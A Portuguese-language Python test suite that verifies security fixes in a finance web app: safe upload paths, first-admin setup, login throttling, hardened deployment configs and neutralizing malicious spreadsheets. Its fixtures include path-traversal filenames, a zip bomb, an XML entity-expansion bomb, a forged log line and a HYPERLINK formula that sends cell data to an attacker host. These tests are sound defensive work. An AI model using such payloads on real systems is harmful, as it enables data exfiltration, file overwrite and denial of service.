"""Testes das correções do relatório de segurança (um bloco por ID)."""
import os
import tempfile
import unittest
from unittest import mock
from pathlib import Path

from core.arquivos import arquivo_temporario, nome_exibicao, sufixo_seguro


class TestA1UploadComNomeDoCliente(unittest.TestCase):
    """A1: o nome enviado pelo navegador nunca define onde o arquivo é gravado."""

    NOMES_MALICIOSOS = ["/etc/passwd", "C:\\ReceitaCNB\\app\\app.py", "..\\..\\app.py", "../../app.py",
                        "\\\\servidor\\c$\\x.xlsx", "planilha.xlsx\x00.py"]

    def test_arquivo_fica_dentro_da_pasta_temporaria(self):
        raiz_temp = Path(tempfile.gettempdir()).resolve()
        for nome in self.NOMES_MALICIOSOS:
            sufixo = sufixo_seguro(nome, (".xlsx", ".xlsm", ".xls"), ".xlsx")
            with arquivo_temporario(b"conteudo", sufixo) as caminho:
                real = caminho.resolve()
                self.assertEqual(real.parent.parent, raiz_temp, nome)
                self.assertTrue(real.parent.name.startswith("receitacnb_"), nome)
                self.assertEqual(real.name, f"envio{sufixo}", nome)
                self.assertEqual(real.read_bytes(), b"conteudo")

    def test_nome_so_para_exibicao(self):
        self.assertEqual(nome_exibicao("C:\\ReceitaCNB\\app\\app.py"), "app.py")
        self.assertEqual(nome_exibicao("../../x/planilha.xlsx"), "planilha.xlsx")
        self.assertEqual(nome_exibicao("a\x00b\x1f.xlsx"), "ab.xlsx")
        self.assertEqual(nome_exibicao(""), "arquivo")

    def test_sufixo_invalido_recusado(self):
        with self.assertRaises(ValueError):
            with arquivo_temporario(b"x", "/../../app.py"):
                pass

    def test_nenhuma_tela_usa_o_nome_do_cliente_como_caminho(self):
        raiz = Path(__file__).resolve().parent.parent / "ui"
        for arq in raiz.glob("*.py"):
            texto = arq.read_text(encoding="utf-8")
            self.assertNotIn("/ arquivo.name", texto, arq.name)
            self.assertNotIn("/ up.name", texto, arq.name)
            self.assertNotIn("mkdtemp()", texto.replace("tempfile.mkdtemp()) / \"conferencia.db\"", ""), arq.name)


if __name__ == "__main__":
    unittest.main()


class TestA2PrimeiroAcesso(unittest.TestCase):
    """A2: com o banco vazio, a tela não cria administrador sem o código de instalação."""

    def setUp(self):
        from core import banco, classificacao
        self.tmp = Path(tempfile.mkdtemp())
        self.con = banco.conectar(self.tmp / "t.db")
        banco.inicializar(self.con)
        classificacao.semear_regras(self.con)
        self.antes = os.environ.pop("CLOUD_FINANCE_CODIGO_INSTALACAO", None)

    def tearDown(self):
        import shutil
        self.con.close()
        os.environ.pop("CLOUD_FINANCE_CODIGO_INSTALACAO", None)
        if self.antes is not None:
            os.environ["CLOUD_FINANCE_CODIGO_INSTALACAO"] = self.antes
        shutil.rmtree(self.tmp)

    def test_sem_codigo_configurado_a_tela_nao_cria(self):
        from core import usuarios as us
        self.assertFalse(us.codigo_instalacao_configurado())
        with self.assertRaises(us.ErroUsuario):
            us.criar_primeiro_administrador(self.con, "intruso", "Intruso", "SenhaForte2026x")
        with self.assertRaises(us.ErroUsuario):
            us.criar_primeiro_administrador(self.con, "intruso", "Intruso", "SenhaForte2026x", codigo="")
        self.assertFalse(us.existe_usuario(self.con))

    def test_codigo_curto_nao_conta_como_configurado(self):
        from core import usuarios as us
        os.environ["CLOUD_FINANCE_CODIGO_INSTALACAO"] = "123"
        with self.assertRaises(us.ErroUsuario):
            us.criar_primeiro_administrador(self.con, "intruso", "Intruso", "SenhaForte2026x", codigo="123")
        self.assertFalse(us.existe_usuario(self.con))

    def test_codigo_errado_e_certo(self):
        from core import usuarios as us
        os.environ["CLOUD_FINANCE_CODIGO_INSTALACAO"] = "codigo-secreto-da-ti-2026"
        with self.assertRaises(us.ErroUsuario):
            us.criar_primeiro_administrador(self.con, "intruso", "Intruso", "SenhaForte2026x", codigo="chute")
        self.assertFalse(us.existe_usuario(self.con))
        u = us.criar_primeiro_administrador(self.con, "admin.fin", "Adm", "SenhaForte2026x",
                                            codigo="codigo-secreto-da-ti-2026")
        self.assertEqual(u.perfil, "administrador")

    def test_script_cria_sem_codigo(self):
        from core import usuarios as us
        u = us.criar_primeiro_administrador(self.con, "admin.fin", "Adm", "SenhaForte2026x", via_script=True)
        self.assertEqual(u.perfil, "administrador")
        with self.assertRaises(us.ErroUsuario):   # e só enquanto não houver usuários
            us.criar_primeiro_administrador(self.con, "outro", "Outro", "SenhaForte2026x", via_script=True)


class TestA3ConfiguracaoStreamlit(unittest.TestCase):
    """A3: .streamlit/config.toml existe, com telemetria desligada e opções seguras."""

    RAIZ = Path(__file__).resolve().parent.parent

    def test_valores(self):
        import tomllib
        cfg = tomllib.loads((self.RAIZ / ".streamlit" / "config.toml").read_text(encoding="utf-8"))
        self.assertIs(cfg["browser"]["gatherUsageStats"], False)
        self.assertIs(cfg["global"]["developmentMode"], False)
        srv = cfg["server"]
        self.assertIs(srv["enableXsrfProtection"], True)
        self.assertIs(srv["enableStaticServing"], False)
        self.assertEqual(srv["fileWatcherType"], "none")
        self.assertLessEqual(srv["maxUploadSize"], 50)
        self.assertIn(cfg["client"]["showErrorDetails"], ("none", False))
        self.assertEqual(cfg["client"]["toolbarMode"], "viewer")

    def test_limite_do_proxy_igual_ao_do_sistema(self):
        import tomllib
        mb = tomllib.loads((self.RAIZ / ".streamlit" / "config.toml").read_text(encoding="utf-8"))["server"]["maxUploadSize"]
        self.assertIn(f"client_max_body_size {mb}m;", (self.RAIZ / "deploy/linux/nginx-receita-cnb.conf").read_text())
        self.assertIn(f'maxAllowedContentLength="{mb * 1024 * 1024}"', (self.RAIZ / "deploy/windows/web.config").read_text())

    def test_dockerfile_copia_a_configuracao(self):
        self.assertIn("COPY .streamlit ./.streamlit", (self.RAIZ / "deploy/docker/Dockerfile").read_text())
        self.assertTrue((self.RAIZ / ".streamlit" / "config.toml").is_file())


class TestM1InjecaoDeFormula(unittest.TestCase):
    """M1: texto iniciado por =, +, -, @, tab ou CR sai como texto no xlsx e com apóstrofo no csv."""

    def setUp(self):
        import json
        import shutil
        from core import banco, classificacao
        from core.importacao import analisar_arquivo, confirmar_importacao
        from tests.test_importacao import REFERENCIA
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        self.con = banco.conectar(self.tmp / "t.db")
        self.addCleanup(self.con.close)
        banco.inicializar(self.con)
        classificacao.semear_regras(self.con)
        self.analise = analisar_arquivo(REFERENCIA)
        confirmar_importacao(self.con, self.analise, "2026-11-09")
        # um pagador "malicioso" na planilha original
        linha = self.con.execute("SELECT id, dados_originais FROM transacoes WHERE linha_planilha = 8").fetchone()
        d = json.loads(linha["dados_originais"])
        d["Pagador"] = '=HYPERLINK("http://atacante/?"&A7;"clique")'
        d["Descrição"] = "=1+1"
        self.con.execute("UPDATE transacoes SET dados_originais = ? WHERE id = ?",
                         (json.dumps(d, ensure_ascii=False), linha["id"]))

    def relatorio(self):
        from core import relatorios
        from core.indicadores import carregar_dataframe
        return relatorios.montar(self.con, "dados", carregar_dataframe(self.con), "09/11/2026", "nenhum",
                                 self.analise.colunas)

    def test_xlsx_grava_como_texto(self):
        import io
        import openpyxl
        from core import relatorios
        ws = openpyxl.load_workbook(io.BytesIO(relatorios.gerar_excel(self.relatorio())))["Dados"]
        cab = [c.value for c in ws[6]]
        linha = {c: cel for c, cel in zip(cab, ws[7])}
        self.assertEqual(linha["Descrição"].value, "=1+1")          # conteúdo preservado
        self.assertEqual(linha["Descrição"].data_type, "s")          # mas como texto
        self.assertEqual(linha["Pagador"].data_type, "s")
        formulas = [c.coordinate for r in ws.iter_rows() for c in r if c.data_type == "f"]
        self.assertEqual(formulas, [])
        self.assertEqual(linha["Valor Bruto"].data_type, "n")         # números continuam números

    def test_csv_prefixa_apostrofo(self):
        from core import relatorios
        txt = relatorios.gerar_csv(self.relatorio()).decode("utf-8-sig")
        self.assertIn(";'=1+1;", txt)
        self.assertIn("'=HYPERLINK(", txt)
        self.assertNotIn(";=", txt)

    def test_regra(self):
        from core.relatorios import eh_texto_perigoso, neutralizar_csv
        for v in ("=1+1", "+5", "-2+3", "@SUM(A1)", "\tx", "\rx"):
            self.assertTrue(eh_texto_perigoso(v), v)
            self.assertEqual(neutralizar_csv(v), "'" + v)
        for v in ("PAGADOR", "R$ 1,00", 12.5, -3, None):
            self.assertFalse(eh_texto_perigoso(v), v)
            self.assertEqual(neutralizar_csv(v), v)


class TestM2FreioDeLogin(unittest.TestCase):
    """M2: tentativas em série numa sessão são freadas; auditoria não cresce por tentativa."""

    def test_50_tentativas_da_mesma_sessao_sao_freadas(self):
        from core.limitador import Limitador
        t = [1000.0]
        lim = Limitador({}, agora=lambda: t[0])
        atrasos, aceitas = [], 0
        for _ in range(50):
            if lim.bloqueado():
                continue
            aceitas += 1
            atrasos.append(lim.atraso())
            t[0] += lim.atraso()
            lim.registrar_falha()
        self.assertEqual(aceitas, 10)                       # bloqueia na 10ª falha
        self.assertEqual(atrasos, [0.0, 0.0, 0.0, 2.0, 4.0, 8.0, 16.0, 30.0, 30.0, 30.0])
        self.assertTrue(lim.bloqueado())
        t[0] += 15 * 60 + 1
        self.assertFalse(lim.bloqueado())                   # libera depois de 15 min

    def test_sucesso_zera(self):
        from core.limitador import Limitador
        lim = Limitador({})
        for _ in range(5):
            lim.registrar_falha()
        lim.registrar_sucesso()
        self.assertEqual(lim.atraso(), 0.0)

    def test_auditoria_agrupa_usuario_inexistente(self):
        import shutil
        from core import banco
        from core import usuarios as us
        tmp = Path(tempfile.mkdtemp())
        con = banco.conectar(tmp / "t.db")
        try:
            banco.inicializar(con)
            for i in range(50):
                us.autenticar(con, f"chute{i}", "x")
            linhas = con.execute("SELECT detalhes FROM auditoria WHERE acao = 'login_falhou'").fetchall()
            self.assertLessEqual(len(linhas), 2)            # 1 por minuto (2 se virar o minuto no meio)
            total = sum(int(r[0].split("minuto: ")[1].split(";")[0]) for r in linhas)
            self.assertEqual(total, 50)
        finally:
            con.close()
            shutil.rmtree(tmp)


class TestM3TelaDeRecuperacao(unittest.TestCase):
    """M3: 5 erros bloqueiam por 15 min (contador fora da sessão); tentativas vão para o log externo."""

    def setUp(self):
        import shutil
        from core import banco, classificacao
        from core import usuarios as us
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        os.environ["CLOUD_FINANCE_LOG_DIR"] = str(self.tmp / "logs")
        self.addCleanup(os.environ.pop, "CLOUD_FINANCE_LOG_DIR", None)
        self.db = self.tmp / "dados" / "cloud_finance.db"
        con = banco.conectar(self.db)
        banco.inicializar(con)
        classificacao.semear_regras(con)
        us.criar_primeiro_administrador(con, "admin.fin", "Adm", "SenhaForte2026x", via_script=True)
        self.backup = banco.fazer_backup(self.tmp / "dados" / "backups", self.db)
        con.close()

    def test_cinco_erros_bloqueiam_por_15_minutos(self):
        from core import recuperacao as rec
        t = [1000.0]
        relogio = lambda: t[0]  # noqa: E731
        for i in range(5):
            r = rec.autenticar_admin(self.db, [self.backup], "admin.fin", f"errada{i}", agora=relogio)
            self.assertFalse(r.ok)
        # "outra sessão" (o contador está no arquivo ao lado do banco): continua bloqueado, até com a senha certa
        self.assertGreater(rec.bloqueado(self.db, agora=relogio), 0)
        self.assertFalse(rec.autenticar_admin(self.db, [self.backup], "admin.fin", "SenhaForte2026x",
                                              agora=relogio).ok)
        t[0] += 15 * 60 + 1
        r = rec.autenticar_admin(self.db, [self.backup], "admin.fin", "SenhaForte2026x", agora=relogio)
        self.assertTrue(r.ok)
        self.assertEqual(r.backup, self.backup)

    def test_nao_aceita_quem_nao_e_administrador_e_nao_altera_o_backup(self):
        from core import recuperacao as rec
        antes = self.backup.read_bytes()
        self.assertFalse(rec.autenticar_admin(self.db, [self.backup], "ninguem", "x").ok)
        self.assertTrue(rec.autenticar_admin(self.db, [self.backup], "admin.fin", "SenhaForte2026x").ok)
        self.assertEqual(self.backup.read_bytes(), antes)

    def test_tentativas_no_log_externo(self):
        from core import recuperacao as rec
        rec.autenticar_admin(self.db, [self.backup], "admin.fin", "errada")
        rec.autenticar_admin(self.db, [self.backup], "admin.fin", "SenhaForte2026x")
        texto = "".join(p.read_text(encoding="utf-8") for p in (self.tmp / "logs").glob("auditoria_*.log"))
        self.assertIn("recuperacao_login_falhou", texto)
        self.assertIn("recuperacao_login |", texto)
        self.assertNotIn("SenhaForte2026x", texto)


class TestM4PastaTemporariaLimpa(unittest.TestCase):
    """M4: planilhas e backups enviados não ficam na pasta temporária."""

    def _sobras(self):
        import glob
        return set(glob.glob(os.path.join(tempfile.gettempdir(), "receitacnb_*")))

    def test_limpa_ao_terminar_e_em_caso_de_erro(self):
        antes = self._sobras()
        with arquivo_temporario(b"planilha", ".xlsx") as c:
            self.assertTrue(c.exists())
        with self.assertRaises(RuntimeError):
            with arquivo_temporario(b"planilha", ".xlsx"):
                raise RuntimeError("erro no meio da leitura")
        self.assertEqual(self._sobras() - antes, set())

    def test_importacao_e_restauracao_nao_deixam_sobras(self):
        import shutil
        from core import banco, classificacao
        from core.importacao import analisar_arquivo, listar_abas
        from tests.test_importacao import REFERENCIA
        antes = self._sobras()
        with arquivo_temporario(REFERENCIA.read_bytes(), ".xlsx") as c:   # mesmo fluxo da tela de importação
            listar_abas(c)
            analisar_arquivo(c, nome_original="planilha.xlsx")
        tmp = Path(tempfile.mkdtemp())
        try:
            con = banco.conectar(tmp / "t.db")
            banco.inicializar(con)
            classificacao.semear_regras(con)
            con.close()
            bk = banco.fazer_backup(tmp / "bk", tmp / "t.db")
            with arquivo_temporario(bk.read_bytes(), ".db") as c:        # mesmo fluxo da restauração
                banco.validar_backup(c)
                banco.restaurar_backup(c, tmp / "t.db")
        finally:
            shutil.rmtree(tmp)
        self.assertEqual(self._sobras() - antes, set())

    def test_arquivo_so_legivel_pelo_dono(self):
        if os.name != "posix":
            self.skipTest("permissões POSIX")
        with arquivo_temporario(b"x", ".db") as c:
            self.assertEqual(c.stat().st_mode & 0o077, 0)
            self.assertEqual(c.parent.stat().st_mode & 0o077, 0)


class TestM5XlsxMalicioso(unittest.TestCase):
    """M5: bomba de compactação e de entidades XML recusadas antes de abrir, sem consumir memória."""

    def setUp(self):
        import shutil
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)

    def _zip(self, nome, membros):
        import zipfile
        caminho = self.tmp / nome
        with zipfile.ZipFile(caminho, "w", zipfile.ZIP_DEFLATED) as z:
            for n, conteudo in membros.items():
                z.writestr(n, conteudo)
        return caminho

    def test_bomba_de_compactacao(self):
        from core.importacao import ErroImportacao, analisar_arquivo
        try:
            import resource
        except ImportError:          # Windows: sem medição de memória, só a recusa
            resource = None
        bomba = self._zip("bomba.xlsx", {"xl/worksheets/sheet1.xml": b"<a>" + b" " * (30 * 1024 * 1024) + b"</a>"})
        self.assertLess(bomba.stat().st_size, 200 * 1024)            # arquivo pequeno...
        memoria_antes = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss if resource else 0
        with self.assertRaises(ErroImportacao) as e:
            analisar_arquivo(bomba)
        self.assertIn("planilha .xlsx válida", str(e.exception))
        if resource:   # recusado sem descompactar: o pico de memória não cresce 30 MB
            self.assertLess(resource.getrusage(resource.RUSAGE_SELF).ru_maxrss - memoria_antes, 20 * 1024)

    def test_tamanho_total_descompactado(self):
        from core.importacao import ErroImportacao, conferir_arquivo_xlsx
        arq = self._zip("grande.xlsx", {"a.bin": os.urandom(2 * 1024 * 1024)})
        with self.assertRaises(ErroImportacao):
            conferir_arquivo_xlsx(arq, limite=1024 * 1024)

    def test_bomba_de_entidades_xml(self):
        from core.importacao import ErroImportacao, analisar_arquivo
        xml = (b'<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;">]>'
               b"<workbook>&lol2;</workbook>")
        arq = self._zip("entidades.xlsx", {"[Content_Types].xml": b"<Types/>", "xl/workbook.xml": xml})
        with self.assertRaises(ErroImportacao):
            analisar_arquivo(arq)

    def test_arquivo_que_nao_e_zip(self):
        from core.importacao import ErroImportacao, analisar_arquivo
        arq = self.tmp / "falso.xlsx"
        arq.write_bytes(b"isto nao e uma planilha")
        with self.assertRaises(ErroImportacao):
            analisar_arquivo(arq)

    def test_planilha_real_passa(self):
        from core.importacao import conferir_arquivo_xlsx
        from tests.test_importacao import REFERENCIA
        conferir_arquivo_xlsx(REFERENCIA)

    def test_defusedxml_nas_dependencias(self):
        req = (Path(__file__).resolve().parent.parent / "requirements.txt").read_text()
        self.assertIn("defusedxml", req)


class TestM6PortaInterna(unittest.TestCase):
    """M6: o Streamlit só escuta localmente; a porta 8501 fica bloqueada para a rede."""

    RAIZ = Path(__file__).resolve().parent.parent

    def test_enderecos_locais_em_todas_as_formas_de_uso(self):
        cfg = (self.RAIZ / "deploy/windows/configuracao.bat").read_text()
        self.assertIn("set STREAMLIT_SERVER_ADDRESS=127.0.0.1", cfg)
        self.assertNotIn("set STREAMLIT_SERVER_ADDRESS=0.0.0.0", cfg)
        self.assertIn("STREAMLIT_SERVER_ADDRESS=127.0.0.1", (self.RAIZ / "deploy/linux/receita-cnb.service").read_text())
        self.assertIn('"STREAMLIT_SERVER_ADDRESS=127.0.0.1"',
                      (self.RAIZ / "deploy/pasta_rede/Abrir Receita CNB.bat").read_text())
        self.assertIn('"127.0.0.1:8501:8501"', (self.RAIZ / "deploy/docker/docker-compose.yml").read_text())

    def test_firewall_no_instalador_windows(self):
        inst = (self.RAIZ / "deploy/windows/instalar_servico.bat").read_text()
        self.assertIn("netsh advfirewall firewall add rule", inst)
        self.assertIn("dir=in action=block protocol=TCP localport=%STREAMLIT_SERVER_PORT%", inst)


class TestM7CabecalhosDoProxy(unittest.TestCase):
    """M7: nginx e IIS enviam os cabeçalhos de segurança e escondem a versão do servidor."""

    RAIZ = Path(__file__).resolve().parent.parent
    CABECALHOS = ["Strict-Transport-Security", "X-Frame-Options", "Content-Security-Policy",
                  "X-Content-Type-Options", "Referrer-Policy"]

    def test_nginx(self):
        conf = (self.RAIZ / "deploy/linux/nginx-receita-cnb.conf").read_text()
        for c in self.CABECALHOS:
            self.assertIn(f'add_header {c} ', conf)
        self.assertIn("server_tokens off;", conf)
        self.assertIn("ssl_protocols TLSv1.2 TLSv1.3;", conf)
        self.assertIn("frame-ancestors 'none'", conf)
        self.assertIn("limit_req zone=receita_cnb", conf)
        self.assertIn("limit_req zone=receita_cnb_envio", conf)

    def test_iis(self):
        import xml.dom.minidom
        texto = (self.RAIZ / "deploy/windows/web.config").read_text()
        doc = xml.dom.minidom.parseString(texto.encode())
        nomes = [e.getAttribute("name") for e in doc.getElementsByTagName("add")]
        for c in self.CABECALHOS:
            self.assertIn(c, nomes)
        self.assertIn("X-Powered-By", [e.getAttribute("name") for e in doc.getElementsByTagName("remove")])
        self.assertEqual(doc.getElementsByTagName("requestFiltering")[0].getAttribute("removeServerHeader"), "true")
        # o bloco que depende de módulo opcional fica comentado (não derruba o site)
        self.assertEqual(doc.getElementsByTagName("dynamicIpSecurity"), [])


class TestB1SessaoAposTrocaDeSenha(unittest.TestCase):
    """B1: redefinir a senha derruba sessões abertas; sessão tem duração máxima absoluta."""

    def setUp(self):
        import shutil
        from core import banco
        from core import usuarios as us
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        self.con = banco.conectar(self.tmp / "t.db")
        self.addCleanup(self.con.close)
        banco.inicializar(self.con)
        us.criar_primeiro_administrador(self.con, "admin.fin", "Adm", "SenhaForte2026x", via_script=True)
        us.criar(self.con, "joana", "Joana", "operador", "SenhaForte2026y", "admin.fin", trocar_senha=False)

    def sessao(self, u, login_em="2026-12-04T08:00:00", ultima="2026-12-04T09:00:00"):
        return {"credencial": u.credencial_versao, "login_em": login_em, "ultima_atividade": ultima}

    def test_redefinir_senha_derruba_sessao_aberta(self):
        from datetime import datetime
        from core import usuarios as us
        agora = datetime(2026, 12, 4, 9, 5)
        sessao = self.sessao(us.buscar(self.con, "joana"))
        self.assertIsNone(us.validar_sessao(sessao, us.buscar(self.con, "joana"), agora))
        us.redefinir_senha(self.con, "joana", "admin.fin")
        self.assertIn("senha foi alterada", us.validar_sessao(sessao, us.buscar(self.con, "joana"), agora))

    def test_troca_pela_propria_pessoa_tambem_muda_a_versao(self):
        from core import usuarios as us
        antes = us.buscar(self.con, "joana").credencial_versao
        us.trocar_senha(self.con, "joana", "SenhaForte2026y", "OutraSenha2026z")
        self.assertEqual(us.buscar(self.con, "joana").credencial_versao, antes + 1)

    def test_duracao_maxima_e_inatividade(self):
        from datetime import datetime
        from core import usuarios as us
        u = us.buscar(self.con, "joana")
        # usando sem parar, mas 11 h depois do login
        self.assertIn("horas após o login", us.validar_sessao(
            self.sessao(u, login_em="2026-12-04T08:00:00", ultima="2026-12-04T18:59:00"), u,
            datetime(2026, 12, 4, 19, 0)))
        # 31 min sem uso
        self.assertIn("sem uso", us.validar_sessao(
            self.sessao(u, login_em="2026-12-04T08:00:00", ultima="2026-12-04T09:00:00"), u,
            datetime(2026, 12, 4, 9, 31)))

    def test_desativado(self):
        from datetime import datetime
        from core import usuarios as us
        sessao = self.sessao(us.buscar(self.con, "joana"))
        us.alterar(self.con, "joana", "admin.fin", ativo=False)
        self.assertIn("desativado", us.validar_sessao(sessao, us.buscar(self.con, "joana"), datetime(2026, 12, 4, 9, 1)))

    def test_banco_antigo_recebe_a_coluna(self):
        import sqlite3
        from core import banco
        antigo = self.tmp / "antigo.db"
        c = sqlite3.connect(antigo)
        c.execute("CREATE TABLE usuarios (id INTEGER PRIMARY KEY, login TEXT, nome TEXT, email TEXT, perfil TEXT,"
                  " senha_hash TEXT, ativo INTEGER, trocar_senha INTEGER, criado_em TEXT, ultimo_acesso TEXT,"
                  " tentativas_falhas INTEGER, bloqueado_ate TEXT)")
        c.commit()
        c.close()
        con = banco.conectar(antigo)
        banco.inicializar(con)
        self.assertIn("credencial_versao", {r[1] for r in con.execute("PRAGMA table_info(usuarios)")})
        con.close()


class TestB2MensagensDeLogin(unittest.TestCase):
    """B2: inexistente, senha errada, desativado e bloqueado recebem a mesma mensagem."""

    def test_mesma_mensagem_e_motivo_na_auditoria(self):
        import shutil
        from core import banco
        from core import usuarios as us
        tmp = Path(tempfile.mkdtemp())
        con = banco.conectar(tmp / "t.db")
        try:
            banco.inicializar(con)
            us.criar_primeiro_administrador(con, "admin.fin", "Adm", "SenhaForte2026x", via_script=True)
            us.criar(con, "desligado", "D", "consulta", "SenhaForte2026y", "admin.fin", trocar_senha=False)
            us.alterar(con, "desligado", "admin.fin", ativo=False)
            us.criar(con, "travado", "T", "consulta", "SenhaForte2026y", "admin.fin", trocar_senha=False)
            for _ in range(us.MAX_TENTATIVAS):
                us.autenticar(con, "travado", "errada")
            msgs = {
                "inexistente": us.autenticar(con, "ninguem", "x").mensagem,
                "senha errada": us.autenticar(con, "admin.fin", "errada").mensagem,
                "desativado": us.autenticar(con, "desligado", "SenhaForte2026y").mensagem,
                "bloqueado": us.autenticar(con, "travado", "SenhaForte2026y").mensagem,
            }
            self.assertEqual(len(set(msgs.values())), 1, msgs)
            detalhes = " ".join(r[0] for r in con.execute("SELECT detalhes FROM auditoria WHERE acao='login_falhou'"))
            self.assertIn("usuário desativado", detalhes)
            self.assertIn("durante o bloqueio", detalhes)
        finally:
            con.close()
            shutil.rmtree(tmp)


class TestB3LogForaDoBanco(unittest.TestCase):
    """B3: a auditoria também vai para um arquivo fora da pasta do banco e sobrevive à restauração."""

    def test_log_sobrevive_a_restauracao(self):
        import shutil
        from core import banco, classificacao
        from core import usuarios as us
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp)
        antes = os.environ.pop("CLOUD_FINANCE_LOG_DIR", None)
        self.addCleanup(lambda: antes and os.environ.__setitem__("CLOUD_FINANCE_LOG_DIR", antes))
        db = tmp / "ReceitaCNB" / "dados" / "cloud_finance.db"
        con = banco.conectar(db)
        banco.inicializar(con)
        classificacao.semear_regras(con)
        us.criar_primeiro_administrador(con, "admin.fin", "Adm", "SenhaForte2026x", via_script=True)
        bk = banco.fazer_backup(db.parent / "backups", db)
        banco.registrar_auditoria(con, "admin.fin", "importacao", "planilha do dia 10")
        con.close()
        banco.restaurar_backup(bk, db)
        con = banco.conectar(db)
        no_banco = [r[0] for r in con.execute("SELECT detalhes FROM auditoria")]
        con.close()
        self.assertNotIn("planilha do dia 10", no_banco)          # o banco voltou ao backup...
        pasta = tmp / "ReceitaCNB" / "logs"                        # ...mas o log fora da pasta de dados guardou
        self.assertTrue(pasta.is_dir())
        texto = "".join(p.read_text(encoding="utf-8") for p in pasta.glob("auditoria_*.log"))
        self.assertIn("| admin.fin | importacao | planilha do dia 10", texto)

    def test_pasta_padrao_fora_da_pasta_de_dados(self):
        from core.log_externo import pasta_logs
        antes = os.environ.pop("CLOUD_FINANCE_LOG_DIR", None)
        try:
            self.assertEqual(pasta_logs(Path("/srv/ReceitaCNB/dados/cloud_finance.db")), Path("/srv/ReceitaCNB/logs"))
        finally:
            if antes:
                os.environ["CLOUD_FINANCE_LOG_DIR"] = antes

    def test_quebra_de_linha_nao_forja_eventos(self):
        import shutil
        from core import log_externo
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp)
        os.environ["CLOUD_FINANCE_LOG_DIR"] = str(tmp)
        self.addCleanup(os.environ.pop, "CLOUD_FINANCE_LOG_DIR", None)
        log_externo.registrar("login_falhou", None, "nome\n2026-01-01 | x | admin | login | forjado")
        linhas = "".join(p.read_text(encoding="utf-8") for p in tmp.glob("*.log")).strip().splitlines()
        self.assertEqual(len(linhas), 1)


class TestB4RestauracaoMantemUsuarios(unittest.TestCase):
    """B4: restaurar pela tela de Configurações mantém usuários, perfis e senhas atuais."""

    def setUp(self):
        import shutil
        from core import banco, classificacao
        from core import usuarios as us
        from core.importacao import analisar_arquivo, confirmar_importacao
        from tests.test_importacao import REFERENCIA
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        self.db = self.tmp / "dados" / "t.db"
        self.con = banco.conectar(self.db)
        banco.inicializar(self.con)
        classificacao.semear_regras(self.con)
        us.criar_primeiro_administrador(self.con, "admin.fin", "Adm", "SenhaAntiga2026", via_script=True)
        us.criar(self.con, "ex.func", "Ex", "operador", "SenhaForte2026y", "admin.fin", trocar_senha=False)
        self.backup = banco.fazer_backup(self.tmp / "bk", self.db)        # backup: senha antiga, ex.func ativo
        # depois do backup: senha trocada, ex.func desligado, pessoa nova e uma importação
        us.trocar_senha(self.con, "admin.fin", "SenhaAntiga2026", "SenhaNova2026x")
        us.alterar(self.con, "ex.func", "admin.fin", ativo=False)
        us.criar(self.con, "nova", "Nova", "consulta", "SenhaForte2026z", "admin.fin", trocar_senha=False)
        confirmar_importacao(self.con, analisar_arquivo(REFERENCIA), "2026-11-09")

    def tearDown(self):
        self.con.close()

    def test_mantem_usuarios_atuais(self):
        from core import banco, restauracao
        from core import usuarios as us
        restauracao.restaurar(self.con, "admin.fin", self.backup)
        con = banco.conectar(self.db)
        try:
            self.assertEqual(con.execute("SELECT COUNT(*) FROM transacoes").fetchone()[0], 0)   # dados do backup
            self.assertTrue(us.autenticar(con, "admin.fin", "SenhaNova2026x").ok)              # senha atual
            self.assertFalse(us.autenticar(con, "admin.fin", "SenhaAntiga2026").ok)
            self.assertFalse(us.buscar(con, "ex.func").ativo)                                  # continua desligado
            self.assertIsNotNone(us.buscar(con, "nova"))
        finally:
            con.close()

    def test_sem_manter_volta_tudo_do_backup(self):
        from core import banco, restauracao
        from core import usuarios as us
        restauracao.restaurar(self.con, "admin.fin", self.backup, manter_usuarios=False)
        con = banco.conectar(self.db)
        try:
            self.assertTrue(us.autenticar(con, "admin.fin", "SenhaAntiga2026").ok)
            self.assertIsNone(us.buscar(con, "nova"))
        finally:
            con.close()

    def test_so_administrador_restaura(self):
        from core import restauracao
        from core.usuarios import SemPermissao
        for quem in ("nova", "ex.func", "ninguem", None):
            with self.assertRaises(SemPermissao):
                restauracao.restaurar(self.con, quem, self.backup)
        self.assertEqual(self.con.execute("SELECT COUNT(*) FROM transacoes").fetchone()[0], 203)   # nada mudou


class TestB5Dependencias(unittest.TestCase):
    """B5: o lockfile com hashes e o pip-audit dependem de internet (rodar na TI); aqui se garante
    que nenhuma dependência fica sem teto de versão e que o script da TI existe."""

    def test_toda_dependencia_tem_teto(self):
        raiz = Path(__file__).resolve().parent.parent
        for linha in (raiz / "requirements.txt").read_text(encoding="utf-8").splitlines():
            linha = linha.split("#")[0].strip()
            if linha:
                self.assertIn("<", linha, linha)

    def test_script_da_ti_existe(self):
        raiz = Path(__file__).resolve().parent.parent
        s = (raiz / "scripts" / "verificar_dependencias.py").read_text(encoding="utf-8")
        self.assertIn("--generate-hashes", s)
        self.assertIn("pip_audit", s)


class TestB6Systemd(unittest.TestCase):
    """B6: unidades systemd com endurecimento (só arquivo de configuração; validar com
    `systemd-analyze security receita-cnb` no servidor)."""

    def test_diretivas(self):
        raiz = Path(__file__).resolve().parent.parent / "deploy" / "linux"
        for nome in ("receita-cnb.service", "receita-cnb-backup.service"):
            s = (raiz / nome).read_text(encoding="utf-8")
            for d in ("NoNewPrivileges=true", "ProtectSystem=strict", "ProtectHome=true", "PrivateTmp=true",
                      "PrivateDevices=true", "CapabilityBoundingSet=\n", "RestrictAddressFamilies=",
                      "UMask=0077", "/var/log/receita-cnb"):
                self.assertIn(d, s, (nome, d))
            self.assertNotIn("ProtectSystem=full", s)


class TestB7Scrypt(unittest.TestCase):
    """B7: scrypt n=2^17 com teto de memória, hash antigo refeito no login, senha mínima de 12."""

    def setUp(self):
        import shutil
        from core import banco
        from core import usuarios as us
        self.tmp = Path(tempfile.mkdtemp())
